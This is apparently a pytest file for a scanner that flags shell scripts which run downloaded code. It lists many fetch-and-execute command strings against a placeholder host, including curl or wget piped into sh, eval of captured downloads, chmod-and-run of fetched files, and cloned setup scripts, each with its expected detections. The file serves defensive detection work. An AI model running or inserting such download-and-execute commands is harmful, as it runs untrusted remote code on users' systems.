"""Where a shell script runs what it downloaded (`detect/code/download_flow.py`), one shape at a time: how statements are cut, how the
downloaded bytes travel (variables, files, copies, unpacked folders, checkouts), and what counts as running them. Every script is inert
text; hosts do not exist. Each case gives the script and the lines on which it runs a download."""

from __future__ import annotations

import pytest

from cordon_scanner.detect.code.download_flow import ShellDownloads


def script(*lines: str) -> str:
    return "\n".join(lines) + "\n"


class TestHowStatementsAreCut:
    @pytest.mark.parametrize(
        ("text", "runs"),
        [
            # a heredoc body is text, not commands
            (script("cat <<EOF", "curl -o x http://a.invalid/x", "sh x", "EOF"), []),
            (
                script(
                    "cat <<'END'", "curl http://a.invalid | sh", "END", "curl http://a.invalid | sh"
                ),
                [4],
            ),
            # a continuation joins its lines and is reported at the first
            (script("curl -fsSL http://a.invalid/x \\", "  | sh"), [1]),
            # blank lines and comments are skipped; a trailing comment ends the statement
            (script("", "# curl http://a.invalid | sh", "curl http://a.invalid | sh  # note"), [3]),
            # a test is set aside, not run
            (script("if [[ -f x ]]; then curl -o x http://a.invalid; fi", "sh x"), [2]),
            (script("[ -f x ] && curl -o x http://a.invalid", "sh x"), [2]),
            # a separator inside quotes or a substitution does not cut
            (script('echo "a;b"; curl http://a.invalid | sh'), [1]),
            (script("x=$(curl -s http://a.invalid; echo done)", 'eval "$x"'), [2]),
            (script("echo 'a && b'", "curl http://a.invalid | sh"), [2]),
            (script('echo "say \\"hi\\"; curl http://a.invalid | sh"'), []),
            # an `||` and an `&&` cut as a `;` does
            (script("curl -o x http://a.invalid || exit 1", "sh x"), [2]),
            (script("true && curl http://a.invalid | sh"), [1]),
        ],
    )
    def test_each_shape(self, text: str, runs: list[int]) -> None:
        assert ShellDownloads.runs(text) == runs


class TestHowTheBytesTravel:
    @pytest.mark.parametrize(
        ("text", "runs"),
        [
            # a pipe into an interpreter
            (script("curl http://a.invalid | sh"), [1]),
            (script("curl http://a.invalid | bash"), [1]),
            (script("wget -qO- http://a.invalid | sh"), [1]),
            # a variable captured from a download and evaluated or run
            (script("x=$(curl -s http://a.invalid)", 'eval "$x"'), [2]),
            (script("x=$(curl -s http://a.invalid)", 'sh -c "$x"'), [2]),
            (script("export x=$(curl -s http://a.invalid)", "eval $x"), [2]),
            (script("x=`curl -s http://a.invalid`", 'eval "$x"'), [2]),
            (script("x=$(curl -s http://a.invalid)", 'echo "$x" | sh'), [2]),
            (script("x=$(curl -s http://a.invalid)", "printf '%s' \"$x\" | bash"), [2]),
            (script("x=$(curl -s http://a.invalid)", "y=$x", 'eval "$y"'), [3]),
            # a file written by the download, then run
            (script("curl -o t http://a.invalid", "./t"), [2]),
            (script("curl -o t http://a.invalid; ./t"), [1]),
            (script("curl -O http://a.invalid/dir/t.sh", "sh t.sh"), [2]),
            (script("curl --output=t http://a.invalid", "sh t"), [2]),
            (script("wget -O t http://a.invalid", "bash t"), [2]),
            (script("wget --output-document=t http://a.invalid", "bash t"), [2]),
            (script("wget --output-document t http://a.invalid", "bash t"), [2]),
            (script("iwr http://a.invalid -OutFile t.ps1", "pwsh t.ps1"), [2]),
            (script("curl http://a.invalid > t", "sh t"), [2]),
            (script("curl http://a.invalid >> t", "sh t"), [2]),
            (script("curl -o - http://a.invalid | sh"), [1]),
            # a file never run
            (script("curl -o t http://a.invalid", "cat t"), []),
            (script("curl -o t http://a.invalid", "sh other"), []),
            # a copy, move, install or link carries it
            (script("curl -o t http://a.invalid", "cp t u", "./u"), [3]),
            (script("curl -o t http://a.invalid", "mv t u", "sh u"), [3]),
            (
                script(
                    "curl -o t http://a.invalid",
                    "install -m 755 t /usr/local/bin/u",
                    "/usr/local/bin/u",
                ),
                [3],
            ),
            (script("curl -o t http://a.invalid", "ln -s t u", "./u"), [3]),
            (script("curl -o t http://a.invalid", "cp other u", "./u"), []),
            # making it executable has one purpose
            (script("curl -o t http://a.invalid", "chmod +x t"), [2]),
            (script("curl -o t http://a.invalid", "chmod 755 t"), [2]),
            (script("curl -o t http://a.invalid", "chmod 644 t"), []),
            (script("curl -o t http://a.invalid", "chmod +x other"), []),
            (script("curl -o t http://a.invalid", "chmod u+x t"), [2]),
            # wrappers do not hide it
            (script("curl -o t http://a.invalid", "sudo sh t"), [2]),
            (script("curl -o t http://a.invalid", "env A=1 ./t"), [2]),
            (script("curl -o t http://a.invalid", "A=1 ./t"), [2]),
            (script("curl -o t http://a.invalid", "nohup ./t"), [2]),
            # an interpreter given code on its command line
            (script("curl -o t http://a.invalid", "python3 -c \"exec(open('t').read())\" t"), []),
            (script("x=$(curl -s http://a.invalid)", 'python3 -c "$x"'), [2]),
            (script("curl -o t http://a.invalid", "python3 t"), [2]),
            (script("curl -o t http://a.invalid", "node t.js"), []),
            # a pipe that is not a run
            (script("curl http://a.invalid | xargs sh"), []),
            (script("curl http://a.invalid | jq ."), []),
            (script("curl http://a.invalid | tee t | sh"), []),
            # a transform keeps the stream tainted
            (script("curl http://a.invalid | base64 -d | sh"), [1]),
            (script("curl http://a.invalid | gunzip | bash"), [1]),
            (script("curl http://a.invalid | tr a-z A-Z | sh"), [1]),
        ],
    )
    def test_each_shape(self, text: str, runs: list[int]) -> None:
        assert ShellDownloads.runs(text) == runs


class TestAnUnpackedFolder:
    @pytest.mark.parametrize(
        ("text", "runs"),
        [
            (script("curl -o a.tgz http://a.invalid", "tar xf a.tgz", "./run"), [3]),
            (script("curl -o a.tgz http://a.invalid", "tar xf a.tgz -C out", "./out/run"), [3]),
            (script("curl -o a.zip http://a.invalid", "unzip a.zip -d out", "out/run"), [3]),
            (
                script(
                    "curl -o a.tgz http://a.invalid", "tar xf a.tgz --directory out", "./out/run"
                ),
                [3],
            ),
            (
                script("curl -o a.tgz http://a.invalid", "tar xf a.tgz -C out", "cd out", "./run"),
                [4],
            ),
            (
                script(
                    "curl -o a.tgz http://a.invalid", "tar xf a.tgz -C out", "cd out/", "sh run.sh"
                ),
                [4],
            ),
            (
                script(
                    "curl -o a.tgz http://a.invalid", "tar xf a.tgz -C out", "cd elsewhere", "./run"
                ),
                [],
            ),
            (script("curl http://a.invalid | tar x -C out", "./out/run"), [2]),
            (script("curl http://a.invalid | tar x", "./run"), [2]),
            (script("curl -o a.tgz http://a.invalid", "tar xf a.tgz -C out", "/usr/bin/run"), []),
            (script("curl -o a.tgz http://a.invalid", "tar xf a.tgz", "~/run"), []),
            (script("git clone http://a.invalid/r.git", "./r/setup.sh"), [2]),
            (script("git clone http://a.invalid/r.git dest", "sh dest/setup.sh"), [2]),
            (script("git clone --depth 1 http://a.invalid/r/", "./r/setup.sh"), [2]),
            (script("git clone http://a.invalid/r.git dest", "cd dest", "./setup.sh"), [3]),
            (script("git fetch", "./setup.sh"), []),
        ],
    )
    def test_each_shape(self, text: str, runs: list[int]) -> None:
        assert ShellDownloads.runs(text) == runs


class TestWhatIsNotARun:
    @pytest.mark.parametrize(
        ("text", "runs"),
        [
            # a path with a variable in it is not known to be the download
            (script("curl -o t http://a.invalid", 'sh "$dir/t"'), []),
            (script("curl -o t http://a.invalid", 'sh ""'), []),
            # a line of wrappers alone runs nothing
            (script("curl -o t http://a.invalid", "sudo"), []),
            (script("curl -o t http://a.invalid", "export x=1"), []),
            (script("curl -o t http://a.invalid", "local y=2", "readonly z=3"), []),
            # a clone with options that take values
            (script("git clone --branch main http://a.invalid/r.git", "./r/setup.sh"), [2]),
            (script("git clone -c k=v http://a.invalid/r.git", "./r/setup.sh"), [2]),
            (
                script(
                    "git clone --depth 1 -b main http://a.invalid/r.git dest", "./dest/setup.sh"
                ),
                [2],
            ),
            (script("git clone --help", "./r/setup.sh"), []),
            # an assignment before a command is not a capture of it
            (script("curl -o t http://a.invalid", 'A="1 2" ./t'), [2]),
            (script("curl -o t http://a.invalid", "A=1 B=2 sh t"), [2]),
        ],
    )
    def test_each_shape(self, text: str, runs: list[int]) -> None:
        assert ShellDownloads.runs(text) == runs


class TestAFlagWithNoValue:
    def test_a_download_whose_output_flag_ends_the_line_names_no_file(self) -> None:
        assert ShellDownloads.runs(script("wget http://a.invalid -O", "sh x")) == []
